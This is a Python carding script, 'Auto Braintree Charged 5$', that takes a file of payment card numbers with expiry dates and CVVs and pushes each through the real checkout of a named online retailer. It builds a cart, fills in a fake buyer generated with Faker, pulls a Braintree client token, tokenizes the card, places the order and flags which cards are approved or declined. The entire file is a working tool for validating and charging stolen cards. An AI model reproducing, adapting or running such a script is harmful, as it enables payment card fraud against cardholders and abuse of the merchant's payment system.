import requests, re, base64, random, string, time, json, uuid
from faker import Faker
from bs4 import BeautifulSoup
from colorama import Fore, init
from cfonts import render
init(autoreset=True)

fake = Faker()

O = '\033[1;31m'
Z = '\033[1;37m'
F = '\033[1;32m'
B = '\033[2;36m'
X = '\033[1;33m'
C = '\033[2;35m'

output = render('FTX', colors=['white', 'red'], align='center')
print(output)
print(X+'________________________________________________')
print(Z+'\nAuto Braintree Charged 5$ | Dev: @mast4rcard')
print(X+'________________________________________________')

file_name = input(B+'YOUR FILE CC NAME : ')
tokbot = input('TOKEN YOUR BOT : ')
idbot = input('ID : ')

def random_name():
    return fake.first_name(), fake.last_name()

def random_email():
    return fake.email()

def random_phone():
    return fake.phone_number()[:10]

def random_address():
    return fake.street_address()

def random_city():
    return fake.city()

def random_zip():
    return fake.postcode()[:5]

def random_hex(length=32):
    return ''.join(random.choices('0123456789abcdef', k=length))

def random_guid():
    return f"{random_hex(8)}-{random_hex(4)}-{random_hex(4)}-{random_hex(4)}-{random_hex(12)}"

def get_card_type(card_number):
    first_four = card_number[:4]
    first_two = card_number[:2]
    first_one = card_number[0]
    if first_two in ['34', '37']:
        return 'American Express'
    if 51 <= int(first_two) <= 55:
        return 'Mastercard'
    if 2221 <= int(first_four) <= 2720:
        return 'Mastercard'
    if first_one == '4':
        return 'Visa'
    if first_four == '6011' or first_two == '65':
        return 'Discover'
    if 644 <= int(first_four[:3]) <= 649:
        return 'Discover'
    return 'Visa'

def get_braintree_token(session, order_id):
    headers = {
        'authority': 'plexaderm.com',
        'accept': '*/*',
        'accept-language': 'tr-TR,tr;q=0.9',
        'referer': 'https://plexaderm.com/checkout/plexaderm/step4',
        'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'user-agent': session.headers['User-Agent'],
        'x-requested-with': 'XMLHttpRequest',
    }
    params = {'orderId': order_id}
    try:
        resp = session.get('https://plexaderm.com/data/GetBraintreeClientToken', params=params, headers=headers, timeout=15)
        data = resp.json()
        encoded_token = data.get('token')
        if encoded_token:
            decoded_token = base64.b64decode(encoded_token).decode('utf-8')
            token_data = json.loads(decoded_token)
            return token_data.get('authorizationFingerprint')
    except:
        pass
    return None

def tokenize_card(session, auth_fingerprint, card_number, exp_month, exp_year, cvv):
    headers = {
        'authority': 'payments.braintree-api.com',
        'accept': '*/*',
        'authorization': f'Bearer {auth_fingerprint}',
        'braintree-version': '2018-05-10',
        'content-type': 'application/json',
        'origin': 'https://assets.braintreegateway.com',
        'referer': 'https://assets.braintreegateway.com/',
        'user-agent': session.headers['User-Agent']
    }
    payload = {
        "clientSdkMetadata": {
            "source": "client",
            "integration": "dropin2",
            "sessionId": random_guid()
        },
        "query": "mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token } }",
        "variables": {
            "input": {
                "creditCard": {
                    "number": card_number,
                    "expirationMonth": exp_month,
                    "expirationYear": exp_year,
                    "cvv": cvv
                },
                "options": {
                    "validate": False
                }
            }
        },
        "operationName": "TokenizeCreditCard"
    }
    try:
        resp = session.post('https://payments.braintree-api.com/graphql', headers=headers, json=payload, timeout=15)
        return resp.json()
    except:
        return {}

def extract_jdialog_message(html):
    match = re.search(r'JDialog\(\s*[\'"]([^\'"]+)[\'"]', html)
    if match:
        return match.group(1)
    return None

def extract_error_message(html):
    match = re.search(r'<div class="errorMessage">(.*?)</div>', html, re.DOTALL)
    if match:
        return match.group(1).strip()
    return None

def extract_result_value(html):
    match = re.search(r'<input type="hidden" id="OrderValidationResult" value="([^"]+)"', html)
    if match:
        return match.group(1)
    return None

def process_card(card_line):
    try:
        card_line = card_line.strip()
        if not card_line:
            return None
        
        card_parts = card_line.split('|')
        if len(card_parts) != 4:
            return f"{card_line} - Invalid format"
        
        card_number, exp_month, exp_year, cvv = card_parts
        exp_month = exp_month.zfill(2)
        exp_year_full = exp_year if len(exp_year) == 4 else f"20{exp_year}"
        card_type = get_card_type(card_number)
        
        session = requests.Session()
        session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
            'Accept-Language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7'
        })
        
        resp = session.get('https://www.plexaderm.com/', timeout=15)
        mvisit = session.cookies.get('mvisit')
        if not mvisit:
            mvisit = str(random.randint(10**15, 10**16-1))
        
        cart_headers = {
            'authority': 'www.plexaderm.com',
            'accept': '*/*',
            'content-type': 'application/json',
            'origin': 'https://www.plexaderm.com',
            'referer': 'https://www.plexaderm.com/',
            'user-agent': session.headers['User-Agent']
        }
        cart_data = {'items': [{'productId': 154562, 'quantity': 1}], 'withCartReset': False}
        cart_resp = session.post('https://www.plexaderm.com/api/cart/add', headers=cart_headers, json=cart_data, timeout=15)
        order_id = None
        if cart_resp.status_code == 200:
            order_id = cart_resp.json().get('orderNumber')
        
        step1_url = f'https://plexaderm.com/checkout/plexaderm/step1?m={mvisit}'
        step1_resp = session.get(step1_url, timeout=15)
        soup = BeautifulSoup(step1_resp.text, 'html.parser')
        
        form_data = {}
        for inp in soup.find_all('input', type='hidden'):
            if inp.get('name') and inp.get('value'):
                form_data[inp['name']] = inp['value']
        
        current_cart_match = re.search(r'var ___currentCart = (\[.*?\]);', step1_resp.text, re.DOTALL)
        if current_cart_match:
            try:
                current_cart = json.loads(current_cart_match.group(1))
                for idx, item in enumerate(current_cart):
                    form_data[f'CartOffers[{idx}].OfferId'] = str(item['offerId'])
                    form_data[f'CartOffers[{idx}].OfferName'] = item['offerName']
                    form_data[f'CartOffers[{idx}].Quantity'] = str(item['quantity'])
            except:
                pass
        
        page_offers_match = re.search(r'var ___pageOffers = (\[.*?\]);', step1_resp.text, re.DOTALL)
        if page_offers_match:
            try:
                page_offers = json.loads(page_offers_match.group(1))
                for idx, item in enumerate(page_offers):
                    form_data[f'PageOffers[{idx}].OfferId'] = str(item['offerId'])
                    form_data[f'PageOffers[{idx}].OfferName'] = item['name']
                    form_data[f'PageOffers[{idx}].Quantity'] = '0'
            except:
                pass
        
        form_data['ContainsCreditCard'] = 'True'
        form_data['ContainsShippingData'] = 'True'
        form_data['ContainsBillingData'] = 'True'
        form_data['ContainsPromoCode'] = 'True'
        form_data['AutoDetectCreditCardType'] = 'True'
        form_data['HasFinalCheckoutButton'] = 'True'
        form_data['ContainsGift'] = 'False'
        form_data['ContainsAdditionalData'] = 'False'
        form_data['ContainsGiftCard'] = 'False'
        form_data['IsEmailConfirmationRequired'] = 'False'
        form_data['IsHidePayPalForMultiPay'] = 'False'
        form_data['ShowCheckoutConfirm'] = 'False'
        form_data['PaymentMethod'] = 'card'
        form_data['MailingListAgreement'] = 'true'
        form_data['SmsListAgreement'] = 'false'
        form_data['PromoCode'] = ''
        form_data['IsZipMismatchConfirmed'] = 'true'
        
        first_name, last_name = random_name()
        email = random_email()
        phone = random_phone()
        address = random_address()
        city = random_city()
        zip_code = random_zip()
        
        form_data['ShippingFirstName'] = first_name
        form_data['ShippingLastName'] = last_name
        form_data['ShippingEmail'] = email
        form_data['ShippingPhone'] = phone
        form_data['ShippingAddress1'] = address
        form_data['ShippingAddress2'] = ''
        form_data['ShippingZip'] = zip_code
        form_data['ShippingCity'] = city
        form_data['ShippingStateId'] = '34'
        form_data['ShippingCountryId'] = '1'
        
        form_data['BillingSameAsShipping'] = 'true'
        form_data['BillingFirstName'] = first_name
        form_data['BillingLastName'] = last_name
        form_data['BillingEmail'] = email
        form_data['BillingPhone'] = phone
        form_data['BillingAddress1'] = address
        form_data['BillingAddress2'] = ''
        form_data['BillingZip'] = zip_code
        form_data['BillingCity'] = city
        form_data['BillingStateId'] = '34'
        form_data['BillingCountryId'] = '1'
        
        if not order_id:
            order_id_match = re.search(r'var ___orderId = "(\d+)"', step1_resp.text)
            if order_id_match:
                order_id = order_id_match.group(1)
            else:
                order_id = str(random.randint(10**7, 10**8-1))
        
        auth_fingerprint = get_braintree_token(session, order_id)
        if not auth_fingerprint:
            return f"{card_line} - Unable to get Braintree token"
        
        tokenize_result = tokenize_card(session, auth_fingerprint, card_number, exp_month, exp_year_full, cvv)
        payment_token = tokenize_result.get('data', {}).get('tokenizeCreditCard', {}).get('token')
        if not payment_token:
            return f"{card_line} - Tokenization failed"
        
        form_data['Token'] = payment_token
        form_data['CreditCardNumber'] = ''
        form_data['CreditCardMonth'] = exp_month
        form_data['CreditCardYear'] = exp_year_full
        form_data['CreditCardSecurityCode'] = ''
        form_data['CreditCardBin'] = card_number[:6]
        form_data['CardType'] = card_type
        
        session.get(f'https://plexaderm.com/checkout/plexaderm/step2?un=1&m={mvisit}', timeout=15)
        
        step4_url = f'https://plexaderm.com/checkout/plexaderm/step4?m={mvisit}'
        post_data = {}
        for key, value in form_data.items():
            if isinstance(value, list):
                for idx, v in enumerate(value):
                    post_data[f"{key}[{idx}]"] = v
            else:
                post_data[key] = value
        
        checkout_headers = {
            'authority': 'plexaderm.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://plexaderm.com',
            'referer': step1_url,
            'user-agent': session.headers['User-Agent']
        }
        
        checkout_resp = session.post(step4_url, headers=checkout_headers, data=post_data, timeout=30, allow_redirects=True)
        
        msg = extract_jdialog_message(checkout_resp.text)
        if not msg:
            msg = extract_error_message(checkout_resp.text)
        if not msg:
            msg = extract_result_value(checkout_resp.text)
        if not msg:
            msg = "No response Dead İ Thnk"
        
        if "approved" in msg.lower() or "charged" in msg.lower() or "success" in msg.lower():
            color = Fore.GREEN
        elif "decline" in msg.lower() or "declined" in msg.lower():
            color = Fore.RED
        else:
            color = Fore.YELLOW
        
        return f"{card_line} - {color}{msg}{Fore.RESET}"
        
    except Exception as e:
        return f"{card_line} - Error: {str(e)}"

try:
    with open(file_name, "r") as f:
        cards = f.readlines()
except FileNotFoundError:
    print(f"{Fore.RED}Not Found File {file_name}{Fore.RESET}")
    exit(1)
   
for card in cards:
    result = process_card(card)
    if result:
        print(result)
    time.sleep(2)